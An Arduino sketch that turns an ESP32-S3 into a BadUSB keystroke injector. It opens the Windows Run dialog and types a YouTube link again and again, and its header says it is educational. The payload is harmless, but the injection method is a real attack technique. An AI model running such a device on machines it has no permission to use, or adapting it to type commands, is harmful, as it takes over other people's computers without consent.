/**
 * @file badUSB_esp32S3.ino
 * @brief Educational BadUSB project using ESP32-S3 as a USB HID keyboard.
 * 
 * This sketch emulates a keyboard to open the Windows Run dialog,
 * type a URL, and press Enter. It is intended for educational and
 * testing purposes only.
 * 
 * Hardware: ESP32-S3 with native USB support
 * Library: USBHIDKeyboard (built into ESP32 Arduino core)
 * 
 * WARNING: Use this only on devices you own or have explicit permission to test.
 * Unauthorized use is illegal and unethical.
 */

#include <Arduino.h>
#include "USB.h"
#include "USBHIDKeyboard.h"

// Global keyboard object
USBHIDKeyboard Keyboard;

// Configuration
const uint32_t INITIAL_DELAY_MS = 5000;   // Wait for host OS to recognize the keyboard
const uint32_t SHORTCUT_DELAY_MS = 100;   // Delay between key presses in a shortcut
const uint32_t TEXT_DELAY_MS = 200;       // Delay after typing text
const uint32_t LOOP_DELAY_MS = 1000;      // Delay before repeating the payload

// Payload: URL to open
const char* PAYLOAD_URL = "https://youtu.be/oaPcRihFodw?si=xo4SADv952AGXjvc";

/**
 * @brief Sends a keyboard shortcut (e.g., Win + key).
 * @param key The key to press together with the left GUI (Windows) key.
 */
void sendShortcut(uint8_t key) {
  Keyboard.press(KEY_LEFT_GUI);
  delay(SHORTCUT_DELAY_MS);
  Keyboard.press(key);
  delay(SHORTCUT_DELAY_MS);
  Keyboard.releaseAll();
  delay(300);
}

/**
 * @brief Types a string of text.
 * @param text Null-terminated string to type.
 */
void typeText(const char* text) {
  Keyboard.print(text);
  delay(TEXT_DELAY_MS);
}

void setup() {
  // Initialize USB HID keyboard
  Keyboard.begin();
  USB.begin();

  // Wait for the host computer to finish enumerating the USB device
  delay(INITIAL_DELAY_MS);
}

void loop() {
  // 1. Open the Run dialog (Windows + R)
  sendShortcut('r');

  // 2. Type the YouTube URL
  typeText(PAYLOAD_URL);

  // 3. Press Enter to open the link in the default browser
  Keyboard.write(KEY_RETURN);

  // 4. Wait before repeating the payload
  delay(LOOP_DELAY_MS);
}
